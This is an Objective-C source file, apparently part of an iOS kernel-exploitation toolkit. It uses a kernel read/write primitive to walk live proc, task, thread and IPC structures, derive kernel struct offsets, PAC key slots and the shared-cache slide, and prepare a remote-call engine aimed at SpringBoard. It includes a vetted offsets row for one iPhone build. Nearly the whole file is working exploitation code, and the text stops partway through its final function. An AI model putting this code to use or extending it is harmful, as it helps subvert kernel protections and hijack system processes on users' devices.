// SPDX-License-Identifier: GPL-3.0-only
//
//  demo_target.m
//
//  Part of Terminus, https://github.com/Revealer-team/Terminus
//  Copyright (C) 2026 Terminus contributors. License: GPL-3.0.
//
//  Upgraded 2027-01-02 with the live-proof layer of the
//  Cyanide-terminus vendored Terminus tree (its rc_layout, a
//  Cyanide-owned addition inside that GPL-3.0 tree, modified for
//  Cyanide since 2026-12-28): snapshot-based candidate scans, the
//  live kstackptr frame proof, the page-bounded shared-cache
//  slide scan, hardware-MTE-conditional pointer canonicalization
//  and the newer-process list walk. Two Cyanide behaviours are
//  deliberately NOT carried over, because this tree's engine
//  differs from Cyanide's legacy overlay: the PAC key slots stay
//  populated on 39-bit kernels and the resolved target is always
//  the Duo target (this tree's remote-call engine is the Duo
//  engine on both pointer widths; see Vendor/Backend/
//  VENDORED.md). The legacy static offsets table and the
//  effective-offsets overlay of the Cyanide tree are likewise
//  not imported as a blind trust source. The 6.4.13 audit
//  restored one narrow piece of that table: a minimal vetted
//  row set (RCVettedRows below) used only as a pointed hint —
//  when the full live scan cannot prove a unique slot, the
//  vetted value for an exactly-listed (machine, build) pair is
//  re-checked against the threads the scan already walked and
//  adopted only on a strict-frame confirmation with no rival
//  slot strictly ahead. Unlisted pairs still run the full scan
//  and fail closed; the layout below remains the only offsets
//  source its engine reads.
//
#import "demo_target.h"

#import "krw.h"
#import "krw_private.h"
#import "krw_util.h"

#import <dlfcn.h>
#import <fcntl.h>
#import <limits.h>
#import <mach-o/dyld.h>
#import <mach/mach.h>
#import <pthread.h>
#import <string.h>
#import <sys/stat.h>
#import <sys/sysctl.h>
#import <sys/utsname.h>
#import <unistd.h>

extern int proc_listpids(uint32_t type, uint32_t typeInfo,
                         void *buffer, int bufferSize);
extern int proc_name(int pid, void *buffer, uint32_t bufferSize);
extern int proc_pidinfo(int pid, int flavor, uint64_t arg,
                        void *buffer, int buffersize);

enum {
    RCProcAllPIDs = 1,
    RCProcPIDOffset = 0x60,
    RCProcPIDHashLinkOffset = 0xa0,
    RCProcListNextOffset = 0,
    RCProcROOffset = 0x18,
    RCProcROTaskOffset = 0x8,
    RCTaskThreadsOffset = 0x50,
    RCTaskItkSpaceOffset = 0x310,
    RCThreadROOwnerOffset = 0,
    RCThreadROTaskOffset = 0x28,
    RCIPCSpaceTableOffset = 0x48,
    RCIPCEntryObjectOffset = 0,
    RCIPCEntrySize = 0x18,
    RCIPCPortKobjectOffset = 0x50,
};

static RCDemoLayout gLayout;
static BOOL gLayoutReady;
static pid_t gSpringBoardPID = -1;
static uint64_t gSpringBoardProc;

static BOOL RCFail(NSString **error, NSString *message)
{
    if (error) *error = message;
    return NO;
}

static BOOL RCRead(uint64_t address, void *output, size_t size)
{
    return krw_kreadbuf(address, output, size) == KRWStatusOK;
}

/* The backend's single hardware MTE flag (KRWTargetHasHardwareMTE,
 * from krw_util). Using it instead of a partial list of non-MTE
 * target enums keeps every non-MTE 42-bit kernel (all M1 iPads,
 * not just Air 5) on canonical pointers in RCPointerForAccess
 * while true MTE devices keep their tags, and leaves this file
 * machine-independent. */
static BOOL RCKernelUsesMTE(void)
{
    return KRWTargetHasHardwareMTE();
}

static uint64_t RCCanonicalize(uint64_t raw, uint32_t bits)
{
    if (bits != 39 && bits != 42) return 0;
    uint64_t mask = (UINT64_C(1) << bits) - 1;
    uint64_t value = raw & mask;
    if (value & (UINT64_C(1) << (bits - 1))) value |= ~mask;
    return value;
}

static uint64_t RCPointerForAccess(uint64_t raw, uint32_t bits)
{
    uint64_t canonical = RCCanonicalize(raw, bits);
    const uint64_t tagMask = UINT64_C(0x0f00000000000000);
    return bits == 42 && RCKernelUsesMTE() ?
        (canonical & ~tagMask) | (raw & tagMask) : canonical;
}

static BOOL RCKernelPointer(uint64_t value, uint32_t bits)
{
    uint64_t canonical = RCCanonicalize(value, bits);
    if (bits == 39) {
        uint64_t top = canonical >> 32;
        return canonical != 0 && top >= UINT64_C(0xffffffc0) &&
            top <= UINT64_C(0xfffffff0);
    }
    uint64_t top = canonical >> 32;
    return canonical != 0 && top >= UINT64_C(0xfffffc00) &&
        top <= UINT64_C(0xfffffeff);
}

static BOOL RCReadPointer(uint64_t address, uint32_t bits, uint64_t *value)
{
    uint64_t raw = 0;
    if (!RCRead(address, &raw, sizeof(raw))) return NO;
    uint64_t resolved = RCPointerForAccess(raw, bits);
    if (!RCKernelPointer(resolved, bits)) return NO;
    *value = resolved;
    return YES;
}

// Decode a pointer from an already-read kernel object snapshot using the
// exact same canonicalization and range check as RCReadPointer. A field
// that would cross the snapshot boundary fails the proof (callers only
// query fields the snapshot was sized to cover).
static BOOL RCSnapPointer(const uint8_t *buf, size_t size, uint32_t fieldOff,
                          uint32_t bits, uint64_t *value)
{
    if (fieldOff + sizeof(uint64_t) <= size) {
        uint64_t raw = 0;
        memcpy(&raw, buf + fieldOff, sizeof(raw));
        uint64_t resolved = RCPointerForAccess(raw, bits);
        if (!RCKernelPointer(resolved, bits)) return NO;
        *value = resolved;
        return YES;
    }
    return NO;
}

static uint64_t RCDecodeSMRPointer(uint64_t raw, uint32_t bits)
{
    if (bits == 39) {
        uint64_t value = RCCanonicalize(raw, bits);
        const uint64_t smrBit = UINT64_C(2) << 37;
        const uint64_t compact = UINT64_C(0xffffffffffffc000) & ~smrBit;
        const uint64_t pointer = UINT64_C(0xffffffffffffffe0) & ~smrBit;
        if ((value & smrBit) == 0) {
            if (value) value = (value & compact) | smrBit;
        } else {
            value = (value & pointer) | smrBit;
        }
        return RCCanonicalize(value, bits);
    }

    const uint64_t mask = (UINT64_C(1) << 42) - 1;
    const uint64_t sign = UINT64_C(1) << 41;
    uint64_t value = raw & mask;
    if ((value & sign) == 0) {
        if (!value) return 0;
        value = (value & ~UINT64_C(0x3fff) & ~sign) | sign;
    } else {
        value &= ~UINT64_C(0x1f);
    }
    uint64_t canonical = RCCanonicalize(value, bits);
    const uint64_t tagMask = UINT64_C(0x0f00000000000000);
    return RCKernelUsesMTE() ?
        (canonical & ~tagMask) | (raw & tagMask) : canonical;
}

static uint32_t RCPIDHash(uint32_t pid)
{
    pid ^= pid >> 16;
    pid *= UINT32_C(0x7feb352d);
    pid ^= pid >> 15;
    pid *= UINT32_C(0x846ca68b);
    pid ^= pid >> 16;
    return pid;
}

static BOOL RCResolveProc(const RCDemoLayout *layout, pid_t wanted,
                          uint64_t *proc, NSString **error)
{
    uint64_t descriptor = 0;
    if (!RCRead(layout->pid_hash_descriptor, &descriptor,
                sizeof(descriptor))) {
        return RCFail(error, @"could not read the PID-hash descriptor");
    }
    unsigned shift = (unsigned)((descriptor >> 48) & 0x3f);
    if (shift < 32 || shift > 63) {
        return RCFail(error, @"PID-hash descriptor has an invalid shift");
    }
    uint64_t mask = UINT64_MAX >> shift;
    if (mask < 7 || mask > UINT32_MAX || (mask & (mask + 1)) != 0) {
        return RCFail(error, @"PID-hash descriptor has an invalid mask");
    }
    // The descriptor stores its bucket-mask shift in bits 55:48. Its low
    // virtual-address bits identify the table, and a 42-bit kernel keeps the
    // table's four-bit MTE allocation tag in bits 59:56. Preserve that tag
    // when the socket primitive later asks the kernel to read the bucket.
    uint64_t table = RCPointerForAccess(
        descriptor, layout->kernel_va_bits);
    uint64_t index = RCPIDHash((uint32_t)wanted) & (uint32_t)mask;
    if (!RCKernelPointer(table, layout->kernel_va_bits) || index > mask) {
        return RCFail(error, @"PID-hash table address is invalid");
    }

    uint64_t rawLink = 0;
    if (!RCRead(table + index * sizeof(uint64_t), &rawLink,
                sizeof(rawLink))) {
        return RCFail(error, @"could not read the PID-hash bucket");
    }
    for (unsigned chain = 0; chain < 24 && rawLink; ++chain) {
        uint64_t link = RCPointerForAccess(
            rawLink, layout->kernel_va_bits);
        if (!RCKernelPointer(link, layout->kernel_va_bits) ||
            link < layout->proc_pid_hash_link) break;
        uint64_t candidate = link - layout->proc_pid_hash_link;
        uint32_t pid = UINT32_MAX;
        if (!RCRead(candidate + layout->proc_pid, &pid, sizeof(pid))) {
            return RCFail(error, @"could not validate a PID-hash entry");
        }
        if (pid == (uint32_t)wanted) {
            *proc = candidate;
            return YES;
        }
        if (!RCRead(link, &rawLink, sizeof(rawLink))) {
            return RCFail(error, @"could not follow the PID-hash chain");
        }
    }
    return RCFail(error, [NSString stringWithFormat:
        @"PID %d is absent from its kernel hash bucket", wanted]);
}

// MARK: - Vetted static rows (hint only, never blind trust)
//
// The diagnosis behind this table (2027-01-02): the original
// port dropped the listed-build static rows entirely, so every
// resolution depended on the sampling live scan below — on
// iPhone18,4 / 24A446 the scan instant found no blocked saved
// state (zero candidates) or a tie, and the live proof failed
// closed even though the build is listed and measured. The
// rows here are the minimum vetted set, taken from the GPL-3.0
// offsets table for the exact build (offsets_24a94425.h in the
// source tree of THIRD_PARTY_NOTICES entry 20/21); a row is
// selected by exact (machine, build) match only and is never
// extrapolated to another model or build.
typedef struct {
    const char *machine;   // uname machine, e.g. "iPhone18,4"
    const char *build;     // kern.osversion, e.g. "24A446"
    uint32_t kstackptr;    // thread_machine_kstackptr
    uint32_t slideField;   // task_shared_region_slide field offset
} RCVettedRow;

static const RCVettedRow RCVettedRows[] = {
    // iPhone Air, iOS 27.0.1 (24A446): kstackptr from the
    // build's vetted offsets header; the slide field offset is
    // inherited from the same base table as the other listed
    // 24A446 rows.
    { "iPhone18,4", "24A446", 0x150, 0x644 },
};

static const RCVettedRow *RCVettedRowForCurrentTarget(void)
{
    struct utsname uts = {0};
    if (uname(&uts) != 0) return NULL;
    char build[32] = {0};
    size_t buildSize = sizeof(build);
    if (sysctlbyname("kern.osversion", build, &buildSize, NULL, 0) != 0)
        return NULL;
    for (size_t i = 0; i < sizeof(RCVettedRows) / sizeof(RCVettedRows[0]); ++i) {
        if (strcmp(uts.machine, RCVettedRows[i].machine) == 0 &&
            strcmp(build, RCVettedRows[i].build) == 0)
            return &RCVettedRows[i];
    }
    return NULL;
}

// kstackptr lives in machine_thread near upcb/contextData and holds the thread's
// blocked kernel stack saved-state frame. Every blocked thread satisfies the
// same frame relationship this tree already relies on in RCDuoA13TROSlot:
// fp at kstack + (spOffset - 0x10) and saved sp at kstack + spOffset, with
// sp < fp < kstack and all three inside the thread's kernel stack window.
// A real kernel saved state also has an LR in the loaded kernel image; that
// separates the kstackptr field from neighbouring machine_thread fields that
// merely happen to contain a plausible fp/sp pair. Real tasks may expose only
// one or two blocked kernel frames, so one confirmation is enough. Choose the
// unique candidate with the most confirmations and fail closed on a tie.
//
// The live scan is inherently sampling: this process's own threads can all be
// in user mode at that instant, leaving no blocked saved state to confirm.
// When the scan cannot prove a unique slot, an exactly-listed vetted row
// (RCVettedRows) may still rescue the resolution — conservatively: the
// vetted value is only a pointed hint, re-checked against the threads the
// scan already walked, and adopted only when at least one strict frame
// confirms it and no other slot has strictly more confirmations on either
// scoreboard. Anything else fails closed, with the two failure shapes
// (no candidate at all vs. a tie) reported separately, with counts.
static BOOL RCResolveKstackPtrOffset(RCDemoLayout *layout, uint64_t firstThread,
                                     const uint8_t *firstBuf, size_t firstSize,
                                     NSString **error)
{
    enum { RCKStackMin = 0x120, RCKStackMax = 0x178,
           RCKStackSlots = (RCKStackMax - RCKStackMin) / 8 + 1 };
    uint32_t counts[RCKStackSlots] = {0};
    uint32_t textCounts[RCKStackSlots] = {0};
    uint64_t visited[32] = {0};
    size_t visitedCount = 0;
    uint64_t cur = firstThread;
    const uint32_t bits = layout->kernel_va_bits;
    const uint32_t chain = layout->thread_task_threads;
    const uint32_t spOff = layout->arm_kernel_saved_state_sp;
    const KRWInfo info = krw_info();
    const uint64_t kernelTextLo = info.kernelBase;
    const uint64_t kernelTextHi = kernelTextLo + 0x08000000ULL;
    const BOOL haveKernelText = kernelTextLo != 0 &&
        kernelTextHi > kernelTextLo;
    if (!spOff || spOff < 0x10 || !chain) {
        return RCFail(error,
            @"live thread kstackptr proof lacks its saved-state anchors");
    }

    while (cur && visitedCount < 32) {
        BOOL seen = NO;
        for (size_t k = 0; k < visitedCount; ++k)
            if (visited[k] == cur) { seen = YES; break; }
        if (seen) break;
        visited[visitedCount++] = cur;

        uint8_t tw[0x80];
        if (visitedCount == 1 && firstBuf && firstSize >= 0x180) {
            memcpy(tw, firstBuf + 0x100, sizeof(tw));
        } else if (!RCRead(cur + 0x100, tw, sizeof(tw))) {
            break;
        }
        for (uint32_t s = 0; s < RCKStackSlots; ++s) {
            uint32_t off = RCKStackMin + s * 8;
            uint64_t raw = 0;
            memcpy(&raw, tw + (off - 0x100), sizeof(raw));
            uint64_t kstack = RCPointerForAccess(raw, bits);
            if (!RCKernelPointer(kstack, bits) || (kstack & 7)) continue;
            uint8_t frames[0x20] = {0};
            if (!RCRead(kstack + (spOff - 0x10), frames, sizeof(frames)))
                continue;
            uint64_t fpRaw = 0, spRaw = 0;
            memcpy(&fpRaw, frames, sizeof(fpRaw));
            memcpy(&spRaw, frames + 0x10, sizeof(spRaw));
            uint64_t lrRaw = 0;
            memcpy(&lrRaw, frames + 8, sizeof(lrRaw));
            uint64_t fp = RCPointerForAccess(fpRaw, bits);
            uint64_t sp = RCPointerForAccess(spRaw, bits);
            uint64_t lr = RCCanonicalize(lrRaw, bits);
            if (RCKernelPointer(fp, bits) && RCKernelPointer(sp, bits) &&
                sp < fp && fp < kstack && (kstack - sp) <= 0x10000) {
                counts[s]++;
                if (haveKernelText && RCKernelPointer(lr, bits) &&
                    lr >= kernelTextLo && lr < kernelTextHi &&
                    (lr & 3) == 0) {
                    textCounts[s]++;
                }
            }
        }

        // task_threads is a LIST_ENTRY chain: le_next holds the next thread_t
        // base pointer (or NULL / queue head at the end), never a link address.
        uint64_t nextThread = 0;
        if (!RCReadPointer(cur + chain, bits, &nextThread) ||
            nextThread == layout->self_task + layout->task_threads ||
            nextThread == firstThread) break;
        if (!RCKernelPointer(nextThread, bits) || (nextThread & 7)) break;
        cur = nextThread;
    }

    uint32_t bestSlot = UINT32_MAX, bestCount = 0;
    BOOL useText = NO;
    for (uint32_t s = 0; s < RCKStackSlots; ++s) {
        if (textCounts[s] > bestCount) {
            bestSlot = s;
            bestCount = textCounts[s];
            useText = YES;
        }
    }
    if (bestSlot == UINT32_MAX) {
        for (uint32_t s = 0; s < RCKStackSlots; ++s) {
            if (counts[s] > bestCount) {
                bestSlot = s;
                bestCount = counts[s];
            }
        }
    }
    BOOL unique = YES;
    if (bestSlot == UINT32_MAX || bestCount == 0) {
        unique = NO;
    } else {
        // Prefer the kernel-text-validated score when any saved state
        // provided one; otherwise fall back to frame-only counts.
        // Either way the winner must be strictly unique. A one-off
        // lookalike slot with fewer confirmations is ignored, while
        // a tied competing slot still fails.
        for (uint32_t s = 0; s < RCKStackSlots; ++s) {
            if (s == bestSlot) continue;
            const uint32_t other = useText ? textCounts[s] : counts[s];
            if (other == bestCount) { unique = NO; break; }
        }
    }
    if (unique) {
        layout->thread_machine_kstackptr = RCKStackMin + bestSlot * 8;
        return YES;
    }

    // Conservative vetted-row recheck (see RCVettedRows): the
    // listed value is adopted only when the scan's own walk
    // confirms it — at least one strict frame on either
    // scoreboard, and no other slot strictly ahead of it on
    // either scoreboard.
    const RCVettedRow *row = RCVettedRowForCurrentTarget();
    if (row && row->kstackptr >= RCKStackMin &&
        row->kstackptr <= RCKStackMax &&
        ((row->kstackptr - RCKStackMin) % 8) == 0) {
        uint32_t v = (row->kstackptr - RCKStackMin) / 8;
        BOOL confirmed = counts[v] >= 1 || textCounts[v] >= 1;
        BOOL rivalAhead = NO;
        for (uint32_t s = 0; s < RCKStackSlots; ++s) {
            if (s == v) continue;
            if (counts[s] > counts[v] || textCounts[s] > textCounts[v])
                rivalAhead = YES;
        }
        if (confirmed && !rivalAhead) {
            layout->thread_machine_kstackptr = row->kstackptr;
            return YES;
        }
    }

    // Split failures, with counts: zero candidates (the sampling
    // instant had no blocked saved state at all) is a different
    // fact from a tie, and the two must not share one sentence.
    // The counts come from the same scoreboard the uniqueness
    // check above used (text-validated when any text score
    // exists, frame-only otherwise) — mixing boards here would
    // report numbers that contradict the actual verdict.
    const uint32_t *board = useText ? textCounts : counts;
    uint32_t total = 0, top = 0, topSlots = 0;
    for (uint32_t s = 0; s < RCKStackSlots; ++s) {
        uint32_t score = board[s];
        total += score;
        if (score > top) { top = score; topSlots = 1; }
        else if (score == top && score > 0) { topSlots++; }
    }
    if (total == 0) {
        return RCFail(error, [NSString stringWithFormat:
            @"live thread kstackptr frame proof found no blocked saved state "
             "(0 candidates across %zu threads scanned)", visitedCount]);
    }
    return RCFail(error, [NSString stringWithFormat:
        @"live thread kstackptr frame proof was not unique "
         "(%u slots tied at %u confirmation(s) across %zu threads scanned)",
        topSlots, top, visitedCount]);
}

static BOOL RCResolveTaskAndThread(RCDemoLayout *layout, NSString **error)
{
    uint64_t procRO = 0;
    uint64_t task = 0;
    uint64_t thread = 0;
    uint64_t selectedThread = 0;
    uint64_t selectedTRO = 0;
    uint64_t selectedOwner = 0;
    uint64_t selectedOwnerTask = 0;
    uint32_t selectedThreadTRO = 0;
    uint32_t selectedThreadROProc = 0;
    size_t matches = 0;

    // These proc, task, and thread_ro fields are common to every supported
    // XNU family. Follow only those owned objects. Snapshot the thread (0x600
    // bytes) and each candidate thread_ro (0x30 bytes, covering owner/troProc/
    // ownerTask) in single reads instead of a dozen separate locked carrier
    // exchanges per candidate.
    uint8_t threadBuf[0x600];
    if (!RCReadPointer(layout->self_proc + RCProcROOffset,
                       layout->kernel_va_bits, &procRO) ||
        !RCReadPointer(procRO + RCProcROTaskOffset,
                       layout->kernel_va_bits, &task) ||
        !RCReadPointer(task + RCTaskThreadsOffset,
                       layout->kernel_va_bits, &thread) ||
        !RCRead(thread, threadBuf, sizeof(threadBuf))) {
        return RCFail(error, @"live proc/task/thread anchors did not resolve");
    }
    for (uint32_t threadTRO = 0x3d0; threadTRO <= 0x448;
         threadTRO += 8) {
        uint32_t chain = threadTRO - 0x10;
        uint64_t predecessor = 0;
        if (!RCSnapPointer(threadBuf, sizeof(threadBuf), chain + 8,
                           layout->kernel_va_bits, &predecessor) ||
            predecessor != task + RCTaskThreadsOffset) continue;
        uint64_t tro = 0;
        uint64_t owner = 0;
        uint64_t ownerTask = 0;
        uint8_t troBuf[0x30];
        if (!RCSnapPointer(threadBuf, sizeof(threadBuf), threadTRO,
                           layout->kernel_va_bits, &tro) ||
            !RCRead(tro, troBuf, sizeof(troBuf)) ||
            !RCSnapPointer(troBuf, sizeof(troBuf), RCThreadROOwnerOffset,
                           layout->kernel_va_bits, &owner) ||
            !RCSnapPointer(troBuf, sizeof(troBuf), RCThreadROTaskOffset,
                           layout->kernel_va_bits, &ownerTask) ||
            owner != thread || ownerTask != task) continue;
        for (uint32_t troProc = 0x18; troProc <= 0x20; troProc += 8) {
            uint64_t ownerProc = 0;
            if (!RCSnapPointer(troBuf, sizeof(troBuf), troProc,
                               layout->kernel_va_bits, &ownerProc) ||
                ownerProc != layout->self_proc) continue;
            ++matches;
            selectedThread = thread;
            selectedTRO = tro;
            selectedOwner = owner;
            selectedOwnerTask = ownerTask;
            selectedThreadTRO = threadTRO;
            selectedThreadROProc = troProc;
        }
    }
    if (matches != 1) {
        return RCFail(error, [NSString stringWithFormat:
            @"live proc/task/thread layout is ambiguous (%zu matches)",
            matches]);
    }

    uint32_t threadChain = selectedThreadTRO - 0x10;
    uint32_t ctid = 0;
    BOOL ctidRead = NO;
    if (layout->thread_ctid + sizeof(ctid) <= sizeof(threadBuf)) {
        memcpy(&ctid, threadBuf + layout->thread_ctid, sizeof(ctid));
        ctidRead = YES;
    } else {
        ctidRead = RCRead(selectedThread + layout->thread_ctid,
                          &ctid, sizeof(ctid));
    }
    if (!ctidRead || ctid == 0 ||
        selectedOwner != selectedThread || selectedOwnerTask != task) {
        return RCFail(error, @"live thread relationship validation failed");
    }

    layout->self_task = task;
    layout->proc_ro = RCProcROOffset;
    layout->proc_ro_task = RCProcROTaskOffset;
    layout->task_threads = RCTaskThreadsOffset;
    layout->thread_task_threads = threadChain;
    layout->thread_t_tro = selectedThreadTRO;
    layout->thread_ro_owner = RCThreadROOwnerOffset;
    layout->thread_ro_proc = selectedThreadROProc;
    layout->thread_ro_task = RCThreadROTaskOffset;
    layout->thread_ro_exc_actions = RCThreadROTaskOffset + 8;

    layout->thread_mach_exc_os_reason = threadChain - 0x50;
    layout->thread_mach_exc_type = layout->thread_mach_exc_os_reason + 4;
    layout->thread_mach_exc_code = layout->thread_mach_exc_os_reason + 8;
    layout->thread_mach_exc_subcode =
        layout->thread_mach_exc_os_reason + 0x10;
    layout->thread_options = 0xc8;
    layout->thread_machine_flags = 0x100;
    layout->arm_kernel_saved_state_sp = 0x60;
    layout->thread_machine_kstackptr = 0;
    if (!RCResolveKstackPtrOffset(layout, thread, threadBuf,
                                  sizeof(threadBuf), error)) {
        return NO;
    }
    // The PAC key slots are present on both the 39-bit (A18/24A446) and
    // 42-bit layouts. The previous 39-bit zeroes were what kept this
    // tree's Duo remote call gated off on iPhone17,1 even though the
    // rest of the layout (including the 39-bit pointer canonicalizers
    // in duo_milestone.m) is already present. (The Cyanide tree
    // zeroes these on 39-bit kernels for its legacy engine; this
    // tree's engine is Duo on both widths, so the slots stay.)
    layout->thread_rop_pid = 0x1d0;
    layout->thread_jop_pid = 0x1d8;
    // This tree's SpringBoard backend uses the Duo remote-call
    // implementation for both VA widths. On 39-bit classic kernels
    // the layout is still a real Duo layout (socket carrier,
    // derived offsets); it is not the legacy 24B156 code path used
    // by older upstream Demo builds.
    layout->target = RCDemoTargetDuo;
    return YES;
}

static BOOL RCResolveIPC(RCDemoLayout *layout, NSString **error)
{
    mach_port_t taskPort = mach_task_self();
    uint64_t space = 0;
    uint64_t rawTable = 0;
    uint64_t port = 0;
    uint64_t object = 0;
    if (!RCReadPointer(layout->self_task + RCTaskItkSpaceOffset,
                       layout->kernel_va_bits, &space) ||
        !RCRead(space + RCIPCSpaceTableOffset, &rawTable,
                sizeof(rawTable))) {
        return RCFail(error, @"live task IPC anchors did not resolve");
    }
    uint64_t table = RCDecodeSMRPointer(rawTable, layout->kernel_va_bits);
    uint64_t entry = table +
        ((uint64_t)(uint32_t)taskPort >> 8) * RCIPCEntrySize;
    if (!RCKernelPointer(table, layout->kernel_va_bits) ||
        !RCReadPointer(entry + RCIPCEntryObjectOffset,
                       layout->kernel_va_bits, &port) ||
        !RCReadPointer(port + RCIPCPortKobjectOffset,
                       layout->kernel_va_bits, &object) ||
        object != layout->self_task) {
        return RCFail(error, @"live task port did not point back to its task");
    }
    layout->task_itk_space = RCTaskItkSpaceOffset;
    layout->ipc_space_table = RCIPCSpaceTableOffset;
    layout->ipc_entry_size = RCIPCEntrySize;
    layout->ipc_entry_object = RCIPCEntryObjectOffset;
    layout->ipc_port_kobject = RCIPCPortKobjectOffset;
    return YES;
}

static BOOL RCDyldSharedCacheSlide(uint32_t *slide)
{
    Dl_info info = {0};
    void *symbol = dlsym(RTLD_DEFAULT, "getpid");
    if (!symbol || dladdr(symbol, &info) == 0 || !info.dli_fbase) return NO;
    for (uint32_t index = 0; index < _dyld_image_count(); ++index) {
        if (_dyld_get_image_header(index) != info.dli_fbase) continue;
        intptr_t value = _dyld_get_image_vmaddr_slide(index);
        if (value < 0 || (uint64_t)value > UINT32_MAX) return NO;
        *slide = (uint32_t)value;
        return YES;
    }
    return NO;
}

static BOOL RCResolveSharedCacheSlide(RCDemoLayout *layout, NSString **error)
{
    uint32_t dyldSlide = 0;
    if (!RCDyldSharedCacheSlide(&dyldSlide)) {
        return RCFail(error, @"could not read the live shared-cache slide");
    }
    const uint64_t expectedSlide = dyldSlide;

    // Read the user-thread kernel address from the already-proven
    // self thread; its stack pointer read doubles as a smoke test
    // of the kstackptr offset the task/thread proof just derived.
    uint64_t thread = 0;
    uint64_t selfStack = 0;
    if (!RCReadPointer(layout->self_task + layout->task_threads,
                       layout->kernel_va_bits, &thread) ||
        !RCReadPointer(thread + layout->thread_machine_kstackptr,
                       layout->kernel_va_bits, &selfStack)) {
        return RCFail(error,
            @"live self thread stack did not resolve for the slide proof");
    }

    // task->shared_region_slide lives in a packed bitfield unit
    // with task->shared_region_count (slide bits 0..11, count bits
    // 12..27 of the unit's low word). It sits in the first 0x900
    // bytes of task. Scan for the exact local slide value. When the
    // local value is 0 (true on A18 / 24A446: this process shares
    // the unslid cache layout), a value match is trivially
    // satisfiable by any zeroed word, so the structural
    // discriminator decides instead: the unique slot whose high
    // word is a zeroed scratch cell AND whose count bits are
    // nonzero (a live shared region always has a nonzero count on
    // a running system). The previous narrow scan (0x620..0x660,
    // exact 32-bit equality, slide 0 rejected outright) could
    // never succeed on those builds.
    //
    // The scan window is bounded by the 4 KiB page containing
    // task's start: the field is proven to live in the first page
    // on every supported build, and the scan must never read
    // across a page boundary — on MTE hardware a faulting
    // tag-checked read is fatal, not recoverable, so the window
    // stays inside the page even though the upstream scan ranges
    // to 0x880.
    const uint64_t taskPageEnd = (layout->self_task & ~0xFFFULL) + 0x1000;
    uint32_t scanEnd = 0x880;
    if (layout->self_task + scanEnd > taskPageEnd) {
        scanEnd = (uint32_t)(taskPageEnd - layout->self_task);
    }
    if (scanEnd < 0x480) {
        return RCFail(error,
            @"task object crosses the page before the slide window");
    }
    uint32_t slideCandidates[64];
    size_t slideCount = 0;
    uint32_t structuralCandidates[64];
    size_t structuralCount = 0;
    for (uint32_t off = 0x480; off <= scanEnd - 8; off += 8) {
        uint64_t raw = 0;
        if (!RCRead(layout->self_task + off, &raw, sizeof(raw))) continue;
        uint32_t slideBits = (uint32_t)(raw & 0xFFFULL);
        uint32_t countBits = (uint32_t)((raw >> 12) & 0xFFFFULL);
        uint32_t highWord = (uint32_t)(raw >> 32);
        if ((uint64_t)slideBits == expectedSlide) {
            if (slideCount < 64) slideCandidates[slideCount++] = off;
        }
        if (highWord == 0 && countBits != 0) {
            if (structuralCount < 64)
                structuralCandidates[structuralCount++] = off;
        }
    }
    // Prefer a slide-value match, but only when the structural
    // discriminator agrees with it; for expectedSlide == 0 the
    // structural set is the proof. Require a unique survivor
    // either way.
    uint32_t slideOff = 0;
    size_t survivors = 0;
    if (expectedSlide != 0 && slideCount > 0) {
        for (size_t i = 0; i < slideCount; ++i) {
            BOOL alsoStructural = NO;
            for (size_t j = 0; j < structuralCount; ++j)
                if (structuralCandidates[j] == slideCandidates[i])
                    alsoStructural = YES;
            if (alsoStructural) { slideOff = slideCandidates[i]; ++survivors; }
        }
    } else {
        for (size_t j = 0; j < structuralCount; ++j) {
            slideOff = structuralCandidates[j];
            ++survivors;
        }
    }
    if (survivors != 1) {
        // Same conservative rule as the kstackptr hint: for an
        // exactly-listed (machine, build) pair, the vetted slide
        // field offset may decide — but only when the live field
        // itself corroborates it. The vetted offset names the
        // field's own byte offset, which need not sit on the
        // scan's 8-byte grid, so corroboration reads the field
        // word directly at that offset: its slide bits must
        // equal the live slide and its region count must be
        // nonzero. A vetted value the live object does not
        // corroborate is never adopted.
        const RCVettedRow *row = RCVettedRowForCurrentTarget();
        BOOL adopted = NO;
        if (row && row->slideField != 0) {
            uint32_t fieldWord = 0;
            if (RCRead(layout->self_task + row->slideField,
                       &fieldWord, sizeof(fieldWord))) {
                uint32_t fieldSlide = fieldWord & 0xFFF;
                uint32_t fieldCount = (fieldWord >> 12) & 0xFFFF;
                if (fieldCount != 0 &&
                    (uint64_t)fieldSlide == expectedSlide) {
                    slideOff = row->slideField;
                    adopted = YES;
                }
            }
        }
        if (!adopted) {
            return RCFail(error, [NSString stringWithFormat:
                @"live shared cache slide field was not unique (%zu candidates)",
                survivors]);
        }
    }
    layout->task_shared_region_slide = slideOff;
    return YES;
}

static BOOL RCResolveProcNames(RCDemoLayout *layout, NSString **error)
{
    char selfName[64] = {0};
    if (proc_name(getpid(), selfName, sizeof(selfName)) <= 0) {
        return RCFail(error, @"could not read this process name");
    }
    size_t nameSize = strnlen(selfName, sizeof(selfName)) + 1;
    if (nameSize < 2 || nameSize > sizeof(selfName)) {
        return RCFail(error, @"this process name is invalid");
    }

    enum { RCProcNameSearchStart = 0x500, RCProcNameSearchSize = 0x100 };
    uint8_t bytes[RCProcNameSearchSize] = {0};
    if (!RCRead(layout->self_proc + RCProcNameSearchStart,
                bytes, sizeof(bytes))) {
        return RCFail(error, @"could not inspect this process name fields");
    }
    for (uint32_t offset = 0;
         offset + nameSize <= sizeof(bytes) &&
         layout->proc_name_count < 4; ++offset) {
        if (memcmp(bytes + offset, selfName, nameSize) != 0) continue;
        layout->proc_name[layout->proc_name_count++] =
            RCProcNameSearchStart + offset;
    }
    if (layout->proc_name_count == 0) {
        return RCFail(error, @"live proc name fields were not found");
    }
    layout->proc_list_next = RCProcListNextOffset;
    return YES;
}

BOOL RCDemoResolveTarget(NSString **error)
{
    RCDemoLayout layout = {0};
    KRWRemoteCallStackLayout stack = {0};
    KRWInfo info = krw_info();
    if (!krw_is_ready() || info.kernelBase == 0 ||
        krw_pid_hash_descriptor(&layout.pid_hash_descriptor) != KRWStatusOK ||
        krw_remotecall_stack_layout(&stack) != KRWStatusOK) {
        return RCFail(error,
            @"KRW has no resolved process or RemoteCall code layout");
    }
    layout.tro_lock_return = stack.lockReturn;
    layout.tro_spill_from_fp = stack.spillFromFP;
    layout.thread_mutex_lck_mtx_data = stack.threadMutexOffset;
    layout.thread_ctid = stack.threadCtidOffset;
    layout.thread_ipc_active = stack.threadIPCActiveOffset;
    layout.thread_ast = stack.threadASTOffset;
    layout.task_exc_guard = stack.taskExcGuardOffset;
    layout.exception_action_size = stack.exceptionActionSize;
    layout.kernel_va_bits = (info.kernelBase >> 40) == 0xffffff ? 39 : 42;
    layout.proc_pid = RCProcPIDOffset;
    layout.proc_pid_hash_link = RCProcPIDHashLinkOffset;
